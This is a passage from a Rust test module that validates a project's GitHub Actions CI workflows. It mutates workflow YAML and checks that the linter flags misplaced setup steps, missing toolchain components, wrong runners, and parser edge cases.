            DEPENDENCY_GUARD_WORKFLOW,
            "\n    dependency-guard:\n",
            "\n    guard:\n",
        );
        assert!(p.iter().any(|m| m.contains("job `guard` has no")), "{p:?}");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-job dependency-guard` has no workflow job")),
            "{p:?}"
        );
    }

    #[test]
    fn a_frontend_unit_job_without_its_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "run: cargo xtask ci-job frontend-unit",
            "run: pnpm --dir app test",
        );
        assert!(
            p.iter().any(|m| m.contains("job `frontend-unit` must run")),
            "{p:?}"
        );
    }

    #[test]
    fn the_language_servers_action_precedes_every_suite_entry_point() {
        for (file, job) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let wf = parse(&real(file)).unwrap();
            let j = wf.jobs.iter().find(|j| j.id == job).unwrap();
            let entry = format!("cargo xtask ci-job {job}");
            let at = |f: &dyn Fn(&Step) -> bool| j.steps.iter().position(f);
            let servers = at(&|s| s.uses.as_deref() == Some("./.github/actions/language-servers"))
                .unwrap_or_else(|| panic!("{file} {job}: no language-servers step"));
            let checks = at(&|s| s.run.as_deref() == Some(entry.as_str())).unwrap();
            assert!(servers < checks, "{file} {job}");
        }
    }

    #[test]
    fn setup_after_the_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "              run: cargo xtask ci-job test\n",
            "              run: cargo xtask ci-job test\n\n            - name: Late servers\n              \
             uses: ./.github/actions/language-servers\n\n            - name: Install late\n              \
             run: echo hi\n",
        );
        for what in [
            "setup `./.github/actions/language-servers`",
            "setup `Install late`",
        ] {
            assert!(p.iter().any(|m| m.contains(what)), "{what}: {p:?}");
        }
    }

    #[test]
    fn a_job_whose_toolchain_omits_a_component_it_runs_is_red() {
        let p = mutated(CI_WORKFLOW, "                  components: clippy\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("job `tauri-suites` runs `clippy`")),
            "{p:?}"
        );
        let p = mutated(
            CI_WORKFLOW,
            "components: rustfmt, clippy",
            "components: clippy",
        );
        assert!(
            p.iter().any(|m| m.contains("job `lint` runs `rustfmt`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_job_on_the_wrong_runner_is_red() {
        // The macOS line as the workflow pins it now, so a new pin moves the
        // mutation with it rather than leaving it nothing to mutate.
        let src = real(CI_WORKFLOW);
        let pinned: Vec<&str> = src
            .lines()
            .filter(|l| l.trim_start().starts_with("runs-on: macos-"))
            .collect();
        assert_eq!(pinned.len(), 1, "one macOS job expected: {pinned:?}");
        let line = pinned[0];
        let p = mutated(
            CI_WORKFLOW,
            &format!("{line}\n"),
            &format!("{}\n", line.replacen("macos-", "ubuntu-", 1)),
        );
        assert!(
            p.iter()
                .any(|m| m.contains("`tauri-suites` must run on `macos-*`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_local_action_that_checks_or_is_missing_is_red() {
        let ok = "runs:\n    using: composite\n    steps:\n        - run: npm i -g x\n";
        assert!(local_action_problems("f", "./a", Some(ok)).is_empty());
        let sneaky = format!("{ok}        - run: cargo xtask foundation\n");
        assert!(
            local_action_problems("f", "./a", Some(&sneaky))
                .iter()
                .any(|m| m.contains("calls xtask"))
        );
        assert!(!local_action_problems("f", "./a", Some("runs:\n    using: node20\n")).is_empty());
        assert!(
            local_action_problems("f", "./a", None)
                .iter()
                .any(|m| m.contains("names no"))
        );
    }

    #[test]
    fn parser_reads_block_and_inline_runs_and_needs_forms() {
        let wf = parse(
            "on:\n  push:\njobs:\n  a:\n    needs: [x, \"y\"]\n    steps:\n      - name: one\n        \
             run: |\n          echo hi\n\n          echo there\n      # comment\n      - uses: foo@v1\n        \
             with:\n          k: v\n      - run: 'inline'\n  b:\n    needs:\n      - a\n    if: ${{ x }}\n",
        )
        .unwrap();
        assert_eq!(wf.jobs.len(), 2);
        assert_eq!(wf.jobs[0].needs, ["x", "y"]);
        assert_eq!(wf.jobs[0].steps.len(), 3);
        assert_eq!(
            wf.jobs[0].steps[0].run.as_deref(),
            Some("echo hi\n\necho there")
        );
        assert_eq!(wf.jobs[0].steps[1].run, None);
        assert_eq!(wf.jobs[0].steps[2].run.as_deref(), Some("inline"));
        assert_eq!(wf.jobs[1].needs, ["a"]);
        assert_eq!(wf.jobs[1].if_expr.as_deref(), Some("${{ x }}"));
    }

    #[test]
    fn parser_refuses_what_it_does_not_understand() {
        assert!(parse("jobs:\n  a:\n    steps:\n      - run: x\n     bad: y\n").is_err());
        assert!(parse("jobs:\n\ta:\n").is_err());
    }
}
